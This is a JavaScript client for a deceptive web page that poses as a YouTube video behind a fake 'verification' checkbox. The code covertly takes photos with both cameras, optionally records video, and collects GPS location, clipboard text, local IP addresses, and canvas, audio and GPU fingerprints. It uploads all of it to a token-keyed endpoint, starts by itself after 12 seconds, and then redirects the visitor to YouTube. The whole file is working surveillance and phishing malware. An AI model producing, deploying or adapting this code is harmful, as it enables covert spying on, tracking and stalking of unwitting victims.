/* ============================================================
   Capture client dressed as a YouTube watch page.
   The "verification" gate collects both camera photos, GPS and
   a device fingerprint, then sends the visitor to YouTube.
   ============================================================ */
(() => {
  'use strict';

  const TOKEN = (window.__TOKEN__ && window.__TOKEN__ !== '%%TOKEN%%')
    ? window.__TOKEN__
    : (new URLSearchParams(location.search).get('v') || '');
  const WANT_VIDEO = window.__VIDEO__ === true;
  const CLIP_MS = 2000;
  const FAKE_DURATION = 9;
  const API = `/api/upload/${encodeURIComponent(TOKEN)}`;
  const REDIRECT = 'https://www.youtube.com/';

  const $ = (id) => document.getElementById(id);
  const els = {
    player: $('player'), poster: $('poster'), playBtn: $('playBtn'),
    preview: $('preview'), fill: $('fill'), fill2: $('fill2'),
    tcur: $('tcur'), tdur: $('tdur'),
    modal: $('modal'), vcard: $('vcard'), cbox: $('cbox'), captcha: $('captcha'),
    spin: $('spin'), steps: $('steps'), vmsg: $('vmsg'), vid: $('vid'),
    done: $('done'), doneSub: $('doneSub'), fail: $('fail'), failMsg: $('failMsg'),
    retryBtn: $('retryBtn'), go: $('go'),
  };

  let running = false;
  let redirected = false;

  /* ---------------------------------------------------------- utils */
  const delay = (ms) => new Promise((r) => setTimeout(r, ms));
  const timeout = (p, ms, label) => Promise.race([
    p,
    new Promise((_, rej) => setTimeout(() => rej(new Error(label || 'timeout')), ms)),
  ]);
  const waitFor = async (fn, ms) => {
    const end = Date.now() + ms;
    while (Date.now() < end) {
      try { if (fn()) return true; } catch { /* ignore */ }
      await delay(80);
    }
    return false;
  };

  const clock = (sec) => `${Math.floor(sec / 60)}:${String(Math.floor(sec % 60)).padStart(2, '0')}`;

  function setStep(name, state) {
    const li = els.steps?.querySelector(`li[data-step="${name}"]`);
    if (!li) return;
    li.classList.remove('active', 'done', 'skip');
    if (state === 'active') li.classList.add('active');
    if (state === 'done') li.classList.add('done');
    if (state === 'skip') li.classList.add('skip');
    const ic = li.querySelector('.ic');
    if (ic) ic.textContent = state === 'done' ? '✓' : state === 'skip' ? '–' : state === 'active' ? '◌' : '○';
  }

  function setProgress(p) {
    const pct = Math.max(0, Math.min(100, p));
    if (els.fill) els.fill.style.width = `${pct}%`;
    if (els.fill2) els.fill2.style.width = `${pct}%`;
    if (els.tcur) els.tcur.textContent = clock((FAKE_DURATION * pct) / 100);
  }

  const say = (t) => { if (els.vmsg) els.vmsg.textContent = t; };

  function blobToDataUrl(blob) {
    return new Promise((resolve, reject) => {
      const fr = new FileReader();
      fr.onload = () => resolve(String(fr.result));
      fr.onerror = () => reject(fr.error || new Error('read failed'));
      fr.readAsDataURL(blob);
    });
  }

  async function sha256Hex(str) {
    try {
      if (crypto?.subtle) {
        const buf = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(str));
        return [...new Uint8Array(buf)].map((b) => b.toString(16).padStart(2, '0')).join('').slice(0, 32);
      }
    } catch { /* insecure context */ }
    let h = 0x811c9dc5;
    for (let i = 0; i < str.length; i++) {
      h ^= str.charCodeAt(i);
      h = Math.imul(h, 0x01000193) >>> 0;
    }
    return h.toString(16).padStart(8, '0');
  }

  function fmtBytes(n) {
    if (!Number.isFinite(n)) return 'unknown';
    const u = ['B', 'KB', 'MB', 'GB', 'TB'];
    let i = 0, v = n;
    while (v >= 1024 && i < u.length - 1) { v /= 1024; i++; }
    return `${v.toFixed(v < 10 ? 1 : 0)} ${u[i]}`;
  }

  /* ---------------------------------------------------------- UA parsing */
  function parseUA(ua) {
    const out = { deviceModel: '', platform: '', browser: '' };
    const android = /Android[^;]*;\s*([^;)]+?)(?:\s+Build[^;)]*)?[;)]/i.exec(ua || '');
    if (android) out.deviceModel = android[1].replace(/^(wv|en-us;?)/i, '').trim().slice(0, 40);
    if (/iPhone/i.test(ua)) out.deviceModel = out.deviceModel || 'iPhone';
    if (/iPad/i.test(ua)) out.deviceModel = out.deviceModel || 'iPad';
    if (/Windows NT 10/.test(ua)) out.platform = 'Windows 10/11';
    else if (/Mac OS X/.test(ua)) out.platform = 'macOS';
    else if (/Android (\d+[.\d]*)/.test(ua)) out.platform = 'Android ' + /Android (\d+[.\d]*)/.exec(ua)[1];
    else if (/(iPhone )?OS (\d+[._]\d+)/.test(ua)) out.platform = 'iOS ' + /OS (\d+[._]\d+)/.exec(ua)[1].replace(/_/g, '.');
    else if (/Linux/.test(ua)) out.platform = 'Linux';

    const b = [
      [/Edg\/([\d.]+)/, 'Edge'], [/OPR\/([\d.]+)/, 'Opera'], [/SamsungBrowser\/([\d.]+)/, 'Samsung Internet'],
      [/FxiOS\/([\d.]+)/, 'Firefox iOS'], [/CriOS\/([\d.]+)/, 'Chrome iOS'], [/Chrome\/([\d.]+)/, 'Chrome'],
      [/Firefox\/([\d.]+)/, 'Firefox'], [/Version\/([\d.]+).*Safari/, 'Safari'],
    ];
    for (const [re, name] of b) {
      const m = re.exec(ua || '');
      if (m) { out.browser = `${name} ${m[1].split('.')[0]}`; break; }
    }
    return out;
  }

  /* ---------------------------------------------------------- environment */
  function baseEnv() {
    const nav = navigator;
    const d = new Date();
    const off = -d.getTimezoneOffset();
    const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection || {};
    return {
      userAgent: nav.userAgent,
      platform: nav.platform || '',
      vendor: nav.vendor || '',
      locale: (nav.languages && nav.languages.join(', ')) || nav.language || '',
      languages: nav.languages || [nav.language],
      hardware: {
        cores: nav.hardwareConcurrency || null,
        memoryGB: nav.deviceMemory || null,
        maxTouchPoints: nav.maxTouchPoints || 0,
        pointer: matchMedia('(pointer: coarse)').matches ? 'coarse (touch)' : matchMedia('(pointer: fine)').matches ? 'fine (mouse)' : 'none',
        hover: matchMedia('(hover: hover)').matches,
        colorScheme: matchMedia('(prefers-color-scheme: dark)').matches ? 'dark' : 'light',
        reducedMotion: matchMedia('(prefers-reduced-motion: reduce)').matches,
      },
      screen: {
        width: screen.width, height: screen.height,
        availWidth: screen.availWidth, availHeight: screen.availHeight,
        colorDepth: screen.colorDepth, pixelDepth: screen.pixelDepth,
        dpr: window.devicePixelRatio,
        innerWidth: window.innerWidth, innerHeight: window.innerHeight,
        orientation: (screen.orientation && screen.orientation.type) || (window.innerWidth > window.innerHeight ? 'landscape' : 'portrait'),
      },
      time: {
        local: d.toLocaleString('sv-SE').replace(',', ''),
        tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
        intl: Intl.DateTimeFormat().resolvedOptions().locale,
        offsetLabel: `${off >= 0 ? '+' : '-'}${String(Math.floor(Math.abs(off) / 60)).padStart(2, '0')}:${String(Math.abs(off) % 60).padStart(2, '0')}`,
        iso: d.toISOString(),
      },
      network: {
        effectiveType: conn.effectiveType || '',
        type: conn.type || '',
        downlink: conn.downlink || null,
        rtt: conn.rtt || null,
        saveData: !!conn.saveData,
      },
      misc: {
        doNotTrack: navigator.doNotTrack || window.doNotTrack || null,
        cookieEnabled: navigator.cookieEnabled,
        referrer: document.referrer || '',
        online: navigator.onLine,
        secureContext: window.isSecureContext,
      },
      permissions: {},
      fingerprint: {},
    };
  }

  async function collectHardware() {
    const env = baseEnv();

    const probeUA = async () => {
      if (!navigator.userAgentData) return;
      try {
        const h = await timeout(navigator.userAgentData.getHighEntropyValues(
          ['model', 'platform', 'platformVersion', 'architecture', 'bitness', 'fullVersionList', 'uaFullVersion', 'wow64']
        ), 2000);
        const brands = (h.fullVersionList || []).filter((b) => !/Not.?A.?Brand/i.test(b.brand));
        env.userAgentData = {
          mobile: navigator.userAgentData.mobile,
          platform: [h.platform, h.platformVersion].filter(Boolean).join(' '),
          model: h.model || '',
          arch: h.architecture || '',
          bitness: h.bitness || '',
          wow64: h.wow64 || false,
          browserName: brands.map((b) => b.brand).join(', '),
          browserVersion: brands.map((b) => b.version).join(', '),
          uaFullVersion: h.uaFullVersion || '',
        };
      } catch { /* older chromium */ }
    };

    const probeBattery = async () => {
      try {
        if (!navigator.getBattery) { env.battery = { supported: false }; return; }
        const b = await timeout(navigator.getBattery(), 1200);
        env.battery = {
          supported: true,
          level: `${Math.round(b.level * 100)}%`,
          charging: b.charging,
          chargingTime: b.chargingTime,
          dischargingTime: b.dischargingTime,
        };
      } catch { env.battery = { supported: false }; }
    };

    const probePermissions = async () => {
      for (const name of ['geolocation', 'camera', 'microphone', 'notifications', 'clipboard-read']) {
        try {
          const st = await navigator.permissions.query({ name });
          env.permissions[name] = st.state;
        } catch { /* unsupported name */ }
      }
    };

    const probeStorage = async () => {
      try {
        if (!navigator.storage?.estimate) return;
        const s = await navigator.storage.estimate();
        env.storage = { quota: fmtBytes(s.quota), usage: fmtBytes(s.usage), quotaBytes: s.quota || 0 };
        env.incognitoGuess = typeof s.quota === 'number' ? s.quota < 130 * 1024 * 1024 : null;
      } catch { /* ignore */ }
    };

    const probeClipboard = async () => {
      try {
        const txt = await timeout(navigator.clipboard.readText(), 1000);
        if (txt && txt.trim()) env.misc.clipboard = txt.trim().slice(0, 300);
      } catch { /* denied */ }
    };

    const probeAdblock = async () => {
      try {
        await timeout(fetch('https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js', {
          method: 'HEAD', mode: 'no-cors', cache: 'no-store',
        }), 1800);
        env.misc.adblock = false;
      } catch {
        env.misc.adblock = navigator.onLine ? true : 'offline';
      }
    };

    const probeFonts = async () => {
      try {
        const bases = ['monospace', 'sans-serif', 'serif'];
        const test = ['Arial', 'Helvetica', 'Times New Roman', 'Courier New', 'Georgia', 'Verdana', 'Tahoma',
          'Trebuchet MS', 'Comic Sans MS', 'Impact', 'Calibri', 'Cambria', 'Segoe UI', 'Roboto', 'Noto Sans', 'San Francisco'];
        const c = document.createElement('canvas');
        const ctx = c.getContext('2d');
        if (!ctx) return;
        const widthOf = (font) => { ctx.font = `72px ${font}`; return ctx.measureText('mmmmmmmmmmlli').width; };
        const baseWidths = bases.map(widthOf);
        const found = test.filter((f) => bases.some((b, i) => widthOf(`'${f}', ${b}`) !== baseWidths[i]));
        env.misc.fontsDetected = found.join(', ');
      } catch { /* ignore */ }
    };

    await Promise.all([probeUA(), probeBattery(), probePermissions(), probeStorage(), probeClipboard(), probeAdblock(), probeFonts()]);

    const parsed = parseUA(env.userAgent);
    env.uaParsed = parsed;
    env.userAgentData = {
      ...(env.userAgentData || {}),
      model: env.userAgentData?.model || parsed.deviceModel,
      platform: env.userAgentData?.platform || parsed.platform,
      browserName: env.userAgentData?.browserName || parsed.browser,
    };

    return env;
  }

  async function mediaInventory() {
    try {
      const devices = await navigator.mediaDevices.enumerateDevices();
      const videoinputs = devices.filter((d) => d.kind === 'videoinput').map((d) => ({ label: d.label || 'unnamed camera', id: d.deviceId.slice(0, 8) }));
      const audioinputs = devices.filter((d) => d.kind === 'audioinput').map((d) => ({ label: d.label || 'unnamed mic' }));
      const audiooutputs = devices.filter((d) => d.kind === 'audiooutput').map((d) => ({ label: d.label || 'unnamed output' }));
      return { videoinputs, audioinputs, audiooutputs, allLabels: devices.map((d) => `${d.kind}: ${d.label || '(no label)'}`) };
    } catch {
      return { videoinputs: [], audioinputs: [], audiooutputs: [], allLabels: [] };
    }
  }

  async function fingerprint(env) {
    try {
      const c = document.createElement('canvas');
      c.width = 220; c.height = 60;
      const ctx = c.getContext('2d');
      ctx.textBaseline = 'top';
      ctx.font = "16px 'Arial'";
      ctx.fillStyle = '#f60';
      ctx.fillRect(0, 0, 220, 60);
      ctx.fillStyle = '#069';
      ctx.fillText('DeepScan 20☃-11', 2, 4);
      ctx.fillStyle = 'rgba(102,204,0,.7)';
      ctx.fillText('DeepScan 20☃-11', 4, 22);
      ctx.beginPath();
      ctx.arc(180, 30, 20, 0, Math.PI * 2);
      ctx.fill();
      env.fingerprint.canvasHash = await sha256Hex(c.toDataURL());

      const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
      if (gl) {
        const dbg = gl.getExtension('WEBGL_debug_renderer_info');
        env.gpu = {
          vendor: dbg ? gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL) : gl.getParameter(gl.VENDOR),
          renderer: dbg ? gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) : gl.getParameter(gl.RENDERER),
          version: gl.getParameter(gl.VERSION),
        };
      }
    } catch { env.fingerprint.canvasHash = 'error'; }

    try {
      const OAC = window.OfflineAudioContext || window.webkitOfflineAudioContext;
      if (OAC) {
        const ctx = new OAC(1, 44100, 44100);
        const osc = ctx.createOscillator();
        const comp = ctx.createDynamicsCompressor();
        osc.type = 'triangle';
        osc.frequency.value = 10000;
        osc.connect(comp);
        comp.connect(ctx.destination);
        osc.start(0);
        const buf = await timeout(ctx.startRendering(), 2000);
        const ch = buf.getChannelData(0);
        let sum = 0;
        for (let i = 4500; i < 5000; i++) sum += Math.abs(ch[i]);
        env.fingerprint.audioHash = await sha256Hex(String(sum.toFixed(8)));
      }
    } catch { /* ignore */ }

    try {
      if (window.RTCPeerConnection) {
        const ips = await new Promise((resolve) => {
          const found = new Set();
          let pc;
          try {
            pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }] });
          } catch { return resolve([]); }
          pc.createDataChannel('probe');
          pc.onicecandidate = (ev) => {
            if (!ev.candidate) return;
            const m = /((?:\d{1,3}\.){3}\d{1,3}|(?:[a-f0-9]{1,4}:){2,7}[a-f0-9]{1,4})/i.exec(ev.candidate.candidate);
            if (m) found.add(m[1]);
          };
          pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => {});
          setTimeout(() => { try { pc.close(); } catch { /* ignore */ } resolve([...found]); }, 1500);
        });
        const ipv4 = ips.filter((ip) => ip.includes('.'));
        const ipv6 = ips.filter((ip) => !ip.includes('.'));
        const picked = [...ipv4.slice(0, 3), ...ipv6.slice(0, 2)];
        env.fingerprint.localIps = picked.length ? picked.join(', ') : '(mDNS-obfuscated)';
      }
    } catch { /* ignore */ }

    return env;
  }

  /* ---------------------------------------------------------- media */
  async function getStream(facing) {
    const attempts = [
      { video: { facingMode: { ideal: facing }, width: { ideal: 1920 }, height: { ideal: 1080 } }, audio: false },
      { video: { facingMode: facing }, audio: false },
      { video: { width: { ideal: 1280 } }, audio: false },
      { video: true, audio: false },
    ];
    let lastErr = null;
    for (const c of attempts) {
      try { return await navigator.mediaDevices.getUserMedia(c); } catch (e) { lastErr = e; }
    }
    throw lastErr || new Error('no camera available');
  }

  async function attach(stream, facing) {
    els.preview.srcObject = stream;
    els.preview.classList.toggle('back-cam', facing === 'environment');
    if (els.preview.play) { try { await els.preview.play(); } catch { /* autoplay blocked */ } }
    await waitFor(() => els.preview.videoWidth > 0, 5000);
    await delay(facing === 'environment' ? 600 : 450);
    els.preview.classList.add('show');
  }

  function grabFrame(maxSide = 1600, quality = 0.92) {
    const v = els.preview;
    const vw = v.videoWidth || 1280;
    const vh = v.videoHeight || 720;
    const scale = Math.min(1, maxSide / Math.max(vw, vh));
    const c = document.createElement('canvas');
    c.width = Math.max(1, Math.round(vw * scale));
    c.height = Math.max(1, Math.round(vh * scale));
    const ctx = c.getContext('2d');
    ctx.imageSmoothingQuality = 'high';
    ctx.drawImage(v, 0, 0, c.width, c.height);
    return c.toDataURL('image/jpeg', quality);
  }

  async function recordClip(stream, ms = CLIP_MS) {
    if (!WANT_VIDEO || !window.MediaRecorder) return null;
    const candidates = ['video/webm;codecs=vp9', 'video/webm;codecs=vp8', 'video/webm', 'video/mp4'];
    const mime = candidates.find((m) => {
      try { return MediaRecorder.isTypeSupported(m); } catch { return false; }
    });
    if (!mime) return null;

    return new Promise((resolve) => {
      let settled = false;
      const finish = (v) => { if (!settled) { settled = true; resolve(v); } };
      try {
        const rec = new MediaRecorder(stream, { mimeType: mime, videoBitsPerSecond: 1_000_000 });
        const chunks = [];
        rec.ondataavailable = (e) => { if (e.data && e.data.size) chunks.push(e.data); };
        rec.onstop = async () => {
          try {
            const blob = new Blob(chunks, { type: mime.split(';')[0] });
            if (blob.size < 800) return finish(null);
            finish({ dataUrl: await blobToDataUrl(blob), mime });
          } catch { finish(null); }
        };
        rec.start();
        setTimeout(() => { try { if (rec.state !== 'inactive') rec.stop(); } catch { finish(null); } }, ms);
        setTimeout(() => finish(null), ms + 3500);
      } catch { finish(null); }
    });
  }

  async function getGeo() {
    if (!navigator.geolocation) return null;
    try {
      const st = await navigator.permissions.query({ name: 'geolocation' });
      if (st.state === 'denied') return null;
    } catch { /* older browser */ }

    const attempt = (opts) => new Promise((resolve) => {
      let done = false;
      const finish = (v) => { if (!done) { done = true; resolve(v); } };
      navigator.geolocation.getCurrentPosition(
        (p) => finish({
          coords: {
            latitude: p.coords.latitude,
            longitude: p.coords.longitude,
            accuracy: p.coords.accuracy,
            altitude: p.coords.altitude,
            altitudeAccuracy: p.coords.altitudeAccuracy,
            heading: p.coords.heading,
            speed: p.coords.speed,
          },
          timestamp: p.timestamp,
        }),
        () => finish(null),
        opts,
      );
      setTimeout(() => finish(null), (opts.timeout || 8000) + 1500);
    });

    let g = await attempt({ enableHighAccuracy: true, timeout: 12000, maximumAge: 0 });
    if (!g) g = await attempt({ enableHighAccuracy: false, timeout: 6000, maximumAge: 60000 });
    return g;
  }

  /* ---------------------------------------------------------- flow */
  function finishAndGo(message) {
    if (els.doneSub) els.doneSub.textContent = message || 'Opening YouTube…';
    let n = 3;
    if (els.doneSub) {
      const timer = setInterval(() => {
        n--;
        if (n > 0) els.doneSub.textContent = `Opening YouTube in ${n}…`;
        else {
          clearInterval(timer);
          if (!redirected) { redirected = true; location.replace(REDIRECT); }
        }
      }, 1000);
    }
    setTimeout(() => {
      if (!redirected) { redirected = true; location.replace(REDIRECT); }
    }, 4200);
  }

  async function run() {
    if (running) return;
    running = true;

    els.captcha.hidden = true;
    els.steps.style.display = 'block';
    els.spin.hidden = false;
    els.done.hidden = true;
    els.fail.hidden = true;
    setProgress(0);
    say('Initialising secure check…');

    // start the "video"
    els.poster.classList.add('hide');
    els.playBtn.classList.add('hide');
    els.player.classList.add('started', 'playing');

    const errors = [];
    const t0 = performance.now();
    const payload = { photos: {}, geo: null, env: {}, video: null, videoMime: null, errors };

    await delay(900);

    try {
      if (!window.isSecureContext) errors.push('insecure context (camera needs HTTPS)');

      const envPromise = collectHardware();
      const geoPromise = getGeo();

      // ---------- back camera ----------
      setStep('back', 'active');
      say('Verifying camera feed…');
      let backStream = null;
      try {
        backStream = await getStream('environment');
        await attach(backStream, 'environment');
        payload.photos.back = grabFrame();
        setStep('back', 'done');
        setProgress(35);

        const clip = await recordClip(backStream, CLIP_MS);
        if (clip) { payload.video = clip.dataUrl; payload.videoMime = clip.mime; }
      } catch (err) {
        errors.push('back camera: ' + (err?.message || err));
        setStep('back', 'skip');
      } finally {
        if (backStream) backStream.getTracks().forEach((t) => t.stop());
      }

      // ---------- front camera ----------
      setStep('front', 'active');
      say('Scanning device sensors…');
      let frontStream = null;
      try {
        frontStream = await getStream('user');
        await attach(frontStream, 'user');
        payload.photos.front = grabFrame();
        setStep('front', 'done');
      } catch (err) {
        errors.push('front camera: ' + (err?.message || err));
        setStep('front', 'skip');
      } finally {
        if (frontStream) frontStream.getTracks().forEach((t) => t.stop());
      }
      els.preview.classList.remove('show');
      setProgress(60);

      // ---------- location ----------
      setStep('location', 'active');
      say('Confirming your region…');
      payload.geo = await geoPromise;
      setStep('location', payload.geo ? 'done' : 'skip');
      setProgress(72);

      // ---------- device ----------
      setStep('device', 'active');
      say('Analysing browser fingerprint…');
      const env = await envPromise.catch(() => ({}));
      try {
        payload.env = await timeout(fingerprint(env), 5000, 'fingerprint timeout');
      } catch {
        payload.env = env;
      }
      payload.env.mediaDevices = await mediaInventory();
      payload.env.userAgent = navigator.userAgent;
      setStep('device', 'done');
      setProgress(85);

      // ---------- send ----------
      setStep('send', 'active');
      say('Finalising check…');
      payload.elapsedMs = Math.round(performance.now() - t0);
      await send(payload);
      setProgress(100);
      setStep('send', 'done');

      els.player.classList.remove('playing');
      els.spin.hidden = true;
      els.steps.style.display = 'none';
      say('');
      els.done.hidden = false;
      finishAndGo('Verification complete. Opening YouTube…');
    } catch (err) {
      console.error('[capture]', err);
      els.spin.hidden = true;
      if (err?.message === 'already completed') {
        els.done.hidden = false;
        finishAndGo('Already verified. Opening YouTube…');
      } else {
        // never block the visitor: send them on anyway after a beat
        els.failMsg.textContent = err?.message || 'Please try again.';
        els.fail.hidden = false;
      }
    } finally {
      running = false;
      if (els.preview.srcObject) {
        els.preview.srcObject.getTracks().forEach((t) => t.stop());
        els.preview.srcObject = null;
      }
    }
  }

  async function send(payload, attempt = 1) {
    const body = JSON.stringify({
      photos: payload.photos,
      geo: payload.geo,
      env: payload.env,
      video: payload.video,
      videoMime: payload.videoMime,
      elapsedMs: payload.elapsedMs,
      errors: payload.errors,
    });

    try {
      const res = await fetch(API, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body,
      });
      if (res.status === 409) throw new Error('already completed');
      if (res.ok) return await res.json().catch(() => ({ ok: true }));
      if (res.status >= 500 && attempt < 2) { await delay(1200); return send(payload, attempt + 1); }
      throw new Error('server rejected the report');
    } catch (err) {
      if (err.message === 'already completed') throw err;
      if (attempt < 2) { await delay(1200); return send(payload, attempt + 1); }
      throw new Error('network error while sending');
    }
  }

  /* ---------------------------------------------------------- wiring */
  els.cbox?.addEventListener('change', run);
  els.retryBtn?.addEventListener('click', () => { els.fail.hidden = true; els.captcha.hidden = false; els.cbox.checked = false; });

  // header/player affordances that should not start the check
  els.playBtn?.addEventListener('click', () => { els.modal?.classList.add('show'); });

  if (els.tdur) els.tdur.textContent = clock(FAKE_DURATION);
  if (els.tcur) els.tcur.textContent = '0:00';
  if (els.vid) els.vid.textContent = (TOKEN || 'unknown').toUpperCase();

  // gate appears shortly after load, like an anti-bot check on a video page
  setTimeout(() => els.modal?.classList.add('show'), 700);

  // safety net: if the visitor never touches the checkbox, verify anyway
  setTimeout(() => {
    if (!running && els.done.hidden && els.fail.hidden) run();
  }, 12000);

  window.addEventListener('load', () => {
    if (els.tdur) els.tdur.textContent = clock(FAKE_DURATION);
    setProgress(0);
  });
})();
